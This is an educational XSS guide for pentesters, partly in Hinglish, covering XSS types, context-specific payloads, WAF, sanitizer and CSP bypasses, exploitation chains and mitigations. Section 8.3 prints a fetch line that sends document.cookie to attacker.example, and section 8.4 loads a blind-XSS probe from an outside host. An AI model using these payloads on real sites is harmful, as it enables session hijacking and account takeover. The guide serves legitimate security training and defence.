# Cross-Site Scripting (XSS): Beginner to Advanced (For Cybersecurity Engineers & Web Pentesters)

> **Note:** Yeh document Cross-Site Scripting (XSS) ko beginner level se lekar advanced cybersecurity, exploitation, aur web pentesting level tak cover karta hai. Har concept, XSS types, execution contexts, payload construction, filters/WAF bypass, DOM-based sinks, CSP bypass, exploitation chains, aur mitigation isi Markdown file ke andar explain kiya gaya hai.

---

## 1. What is XSS? (Beginner)

**Cross-Site Scripting (XSS)** is a web vulnerability that allows an attacker to inject malicious client-side scripts (usually JavaScript) into web pages viewed by other users.

When the victim's browser renders the page, the injected script executes in the **origin/context of the vulnerable website**, allowing the attacker to:
- Steal session cookies and tokens
- Perform actions as the victim
- Deface the page or redirect to phishing sites
- Capture keystrokes and form inputs
- Bypass CSRF protections
- Pivot to internal systems via victim's browser

**Why it matters in Cybersecurity & Pentesting:**
- XSS is one of the most common and impactful web vulnerabilities.
- It targets the **client-side trust boundary**—users trust the site, and XSS abuses that trust.
- Can chain with CSRF, session hijacking, credential theft, and wormable self-propagation.
- Appears in HTML, attributes, JS contexts, URLs, DOM sinks, and even PDFs/emails.

**Hinglish:** XSS matlab attacker website ke page mein apna JavaScript ghusa deta hai. Jab victim page kholta hai, script uske browser mein chal jaata hai—cookie chori, account takeover, ya CSRF bypass ho sakta hai.

---

## 2. How Browsers Execute Web Content (Refresher)

- **HTML parsing:** Browser builds DOM from HTML.
- **JavaScript execution:** Scripts run in page context with access to `document`, `window`, cookies (unless HttpOnly), localStorage.
- **Same-Origin Policy (SOP):** Scripts can access resources only from same scheme, host, port—unless CORS allows otherwise.
- **Execution contexts matter:** A payload valid in HTML body may fail inside an attribute, `<script>`, URL, or CSS context.

**Pentester Note:** Always identify the exact injection context before crafting payloads.

---

## 3. Types of XSS

### 3.1 Reflected XSS
- Malicious input is immediately returned in the response without being stored.
- Usually delivered via crafted URL (e.g., search query, error message).
- Requires victim to click a malicious link or submit a crafted form.

**Example flow:** User input in `?q=<script>alert(1)</script>` reflects into HTML unescaped.

### 3.2 Stored XSS (Persistent)
- Malicious input is stored on the server (database, file, cache) and served to other users.
- Highest impact; can affect many users and persist over time.
- Common in comments, profiles, messages, support tickets, logs, admin panels.

### 3.3 DOM-based XSS
- Vulnerability exists entirely in client-side JavaScript.
- Untrusted data from `location`, `document.referrer`, `postMessage`, `localStorage`, etc. flows into dangerous sinks (`innerHTML`, `eval`, `document.write`) without sanitization.
- Server may never see the payload; reflected/stored classification does not apply.

### 3.4 Self-XSS
- Attacker convinces victim to paste malicious code into their own browser console.
- Often combined with social engineering; low severity but used in chained attacks.

### 3.5 Mutated XSS (mXSS)
- Browser re-parses and mutates HTML in a way that turns a seemingly safe sanitized string into executable script.
- Common when innerHTML/sanitizer behavior differs from initial parsing.

### 3.6 Blind XSS
- Payload executes in a different context, often an admin panel or backend tool, and attacker cannot see immediate output.
- Requires out-of-band callback (e.g., XSS Hunter, Burp Collaborator) to detect execution.

---

## 4. XSS Impact & Business Risk

- **Session hijacking:** Steal cookies/session tokens (if not HttpOnly).
- **Account takeover:** Perform actions as victim, change email/password.
- **Data theft:** Read DOM, localStorage, tokens, CSRF tokens.
- **Wormable propagation:** Stored XSS in social features can spread.
- **CSRF bypass:** Use victim's browser to perform authenticated actions.
- **Defacement & phishing:** Modify page content, redirect to malicious sites.
- **Client-side reconnaissance:** Internal network probing, SSRF-like behavior via browser.
- **Chained exploitation:** With CSRF, open redirect, OAuth flows, or admin panel access.

---

## 5. Where XSS Appears (Injection Points)

- URL parameters and path segments
- Form fields (input, textarea, select)
- HTTP headers reflected in responses (User-Agent, Referer, Host, X-Forwarded-For)
- Cookies reflected in HTML/JS
- JSON responses rendered into DOM
- Error messages, flash messages, search results
- File upload filenames/metadata
- Markdown/rich text editors (comments, profiles, messages)
- PDF generators, email templates, support ticket systems
- DOM sources: `location.hash`, `location.search`, `document.URL`, `document.referrer`, `window.name`, `postMessage`, `localStorage`

---

## 6. Identifying XSS: Testing Methodology

### 6.1 Step 1 - Map Inputs and Reflections
- Identify all user-controlled inputs and where they appear in responses.
- Use unique markers (e.g., `xss1234`) to detect reflections.
- Check URL, body, headers, cookies, and DOM.

### 6.2 Step 2 - Determine Context
- HTML body context
- HTML attribute context (inside `value=""`, `href=""`, `src=""`, `on*`)
- JavaScript string context (inside `<script>var x='...'</script>`)
- JavaScript code context (inside `<script>function f(){ ... }</script>`)
- CSS context (`style=""`, `<style>`)
- URL/URI context (`href`, `src`, `action`)
- DOM sink context (`innerHTML`, `document.write`, `eval`)
- JSON/JS data contexts

### 6.3 Step 3 - Craft Context-Specific Payload
- HTML body: `<script>alert(1)</script>`, `<img src=x onerror=alert(1)>`
- Attribute: `" onmouseover="alert(1)`, `' autofocus onfocus=alert(1)`
- JS string: `';alert(1);//`, `\';alert(1);//`
- URL: `javascript:alert(1)`
- DOM sinks: `#<img src=x onerror=alert(1)>` if innerHTML sink

### 6.4 Step 4 - Verify Execution and Impact
- Use benign `alert(1)` or console log first.
- Progress to cookie theft PoC, CSRF PoC, or out-of-band callback.
- Confirm execution context (same-origin, CSP, HttpOnly status).

### 6.5 Testing Tools
- Burp Suite (Repeater, Intruder, Scanner), OWASP ZAP
- Browser DevTools for DOM inspection
- XSS Hunter / Burp Collaborator for blind XSS
- `dalfox`, `XSStrike`, `xsser` for automated discovery (use responsibly)

---

## 7. Payload Construction by Context (Beginner to Advanced)

### 7.1 HTML Body Context
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<details open ontoggle=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
```

### 7.2 HTML Attribute Context
```html
" onmouseover="alert(1)
" autofocus onfocus="alert(1)
' onmouseover='alert(1)
"><script>alert(1)</script>
```

### 7.3 JavaScript String Context
```javascript
';alert(1);//
\';alert(1);//
</script><script>alert(1)</script>
```

### 7.4 JavaScript Code Context
- If input lands directly in JS code, break syntax and execute:
```javascript
;alert(1);//
```

### 7.5 URL/HREF Context
```html
javascript:alert(1)
data:text/html,<script>alert(1)</script>
```

### 7.6 CSS Context
- Older browsers allowed `expression()`; modern browsers restrict. CSS injection can still leak data via selectors/background URLs in some contexts.

### 7.7 DOM Sink Context
- If code uses `innerHTML = location.hash`, payload:
```html
#<img src=x onerror=alert(1)>
```

---

## 8. Advanced Bypass Techniques

### 8.1 Filter & WAF Bypass Concepts
- **Encoding:** URL, HTML entity, Unicode, double encoding, mixed case.
- **Tag/Attribute variation:** `<img>`, `<svg>`, `<details>`, `<iframe srcdoc>`, `<math>`, `<marquee>`.
- **Event handlers:** `onerror`, `onload`, `onfocus`, `onmouseover`, `ontoggle`, `onanimationstart`.
- **Whitespace/comment tricks:** `/**/`, tabs, newlines, null bytes where applicable.
- **Broken parsing differentials:** Browser vs sanitizer vs WAF differences (mXSS).
- **JavaScript URI variations:** `java\nscript:`, `java\tscript:`, HTML entity encoded.
- **CSP bypass:** JSONP endpoints, AngularJS gadgets, script gadgets, unsafe-inline, nonce reuse.

### 8.2 Sanitizer Bypasses (mXSS)
- Sanitizers that parse HTML differently than browser can be bypassed.
- Example: `<math><mtext><table><mglyph><style><!--</style><img title="--><img src=1 onerror=alert(1)>">`
- Keep payloads benign for PoC; do not use destructive payloads.

### 8.3 Cookie Theft & Session Hijack PoC
```javascript
fetch('https://attacker.example/?c='+encodeURIComponent(document.cookie))
```
- Only works if cookie lacks `HttpOnly`.
- Modern apps often use `HttpOnly`, `SameSite`, and token-based auth—adapt PoC accordingly.

### 8.4 Blind XSS Detection
```javascript
<script src="https://xss.example/probe.js"></script>
```
- Use out-of-band callbacks (XSS Hunter, Burp Collaborator).
- Common in admin panels, logs, support tickets, CRM integrations.

### 8.5 DOM XSS Sources & Sinks

**Sources:**
- `location.hash`, `location.search`, `location.href`, `location.pathname`
- `document.URL`, `document.referrer`, `document.cookie`
- `window.name`
- `postMessage` event data
- `localStorage`, `sessionStorage`
- `history.state`
- `innerText` / `textContent` (safe sinks in some contexts)

**Sinks:**
- `innerHTML`, `outerHTML`, `document.write`, `document.writeln`
- `eval`, `Function`, `setTimeout`/`setInterval` with strings
- `element.setAttribute` (dangerous for URL/event attributes)
- `location` assignment with `javascript:` URIs
- `jQuery.html()`, `$.parseHTML()`
- `v-html` (Vue), `dangerouslySetInnerHTML` (React), `[innerHTML]` (Angular)

---

## 9. CSP (Content Security Policy) & XSS

### 9.1 What CSP Does
- Restricts sources of scripts, styles, images, frames, etc.
- Mitigates XSS by blocking inline scripts and untrusted origins.

### 9.2 CSP Bypass Concepts (Authorized Only)
- `unsafe-inline`, `unsafe-eval` weaknesses.
- Whitelisted CDN with user-uploaded content (JSONP, AngularJS gadgets).
- Nonce reuse or predictable nonces.
- `base-uri` missing → `<base>` tag injection.
- `script-src` wildcards or data: URIs.

### 9.3 Testing CSP
- Inspect CSP header (`Content-Security-Policy`).
- Check `script-src`, `object-src`, `base-uri`, `frame-ancestors`.
- Use browser console to observe CSP violations.
- Report misconfigurations as findings even without full exploit.

---

## 10. Exploitation Chains & Impact Escalation

- **XSS + CSRF:** Read CSRF token from DOM and submit authenticated action.
- **XSS + Session Hijack:** Steal cookies/tokens if not HttpOnly/SameSite protected.
- **XSS + Open Redirect:** Craft convincing phishing flow.
- **XSS + OAuth:** Manipulate OAuth flows, steal tokens.
- **XSS + Admin Panel:** Stored XSS in user content reviewed by admins.
- **XSS + Service Worker:** Persistent client-side control (advanced, requires scope).

**Note:** For PoC, use benign `alert(1)` or a harmless callback; never steal real user data.

---

## 11. False Positives & Verification

- **Reflection without execution:** Input appears in HTML but escaped/sanitized.
- **CSP blocking:** Payload executes syntactically but blocked by CSP; still a finding if CSP weak.
- **Different context:** Payload valid in HTML body may not work inside attribute or JS string.
- **WAF blocking:** Response may be modified/blocked; verify actual behavior in browser.
- **Self-XSS:** Requires victim interaction; lower severity.
- **DOM XSS source/sink mismatch:** Data flows but sink is safe (`textContent`).

---

## 12. Defense & Mitigation (For Reporting/Remediation)

- **Output encoding:** Context-aware encoding (HTML, attribute, JS, URL, CSS).
- **Input validation:** Allowlists, schema validation (defense in depth, not sole control).
- **CSP:** Strict policies, nonces/hashes, no `unsafe-inline`.
- **HttpOnly & SameSite cookies:** Reduce session theft and CSRF.
- **Framework escaping:** React/Vue/Angular auto-escape by default; avoid `dangerouslySetInnerHTML`.
- **Sanitizers:** DOMPurify or equivalent for rich text; keep updated.
- **Trusted Types:** Enforce safe DOM sinks in modern browsers.
- **WAF:** Rule-based filtering (defense in depth, not sole control).

---

## 13. XSS Testing Checklist (For Web Pentesters)

- [ ] Scope and permitted testing confirmed.
- [ ] All inputs mapped (URL, body, headers, cookies, DOM).
- [ ] Reflection points identified with unique markers.
- [ ] Injection contexts determined (HTML, attr, JS, URL, DOM).
- [ ] Context-specific benign payloads tested.
- [ ] DOM sources and sinks analyzed.
- [ ] Stored XSS tested in persistent fields (comments, profiles, tickets).
- [ ] Blind XSS tested with out-of-band callbacks where relevant.
- [ ] WAF/filter behavior observed and bypass techniques attempted (authorized).
- [ ] CSP header inspected and weaknesses noted.
- [ ] Impact assessed (cookie flags, token storage, CSRF tokens).
- [ ] PoC documented safely (no real data theft).
- [ ] False positives filtered and confidence assigned.
- [ ] Findings documented with context, payload, impact, remediation.

---

## 14. Tools & Practice Labs

| Category | Tools / Resources |
| :--- | :--- |
| Intercept/Proxy | Burp Suite, OWASP ZAP |
| Automated scanners | `dalfox`, `XSStrike`, `xsser` (authorized only) |
| Blind XSS | XSS Hunter, Burp Collaborator |
| DOM analysis | Browser DevTools, DOM Invader (Burp) |
| Payload lists | PayloadsAllTheThings, SecLists XSS |
| Labs | PortSwigger Web Security Academy (XSS labs), PentesterLab, HackTheBox, TryHackMe |

---

## 15. Final Note

XSS is not just `<script>alert(1)</script>`. It is a context-driven client-side trust violation. Master HTML/JS parsing, DOM sinks, encoding, CSP, and browser behavior—because the difference between a valid PoC and a failed payload is almost always the execution context.
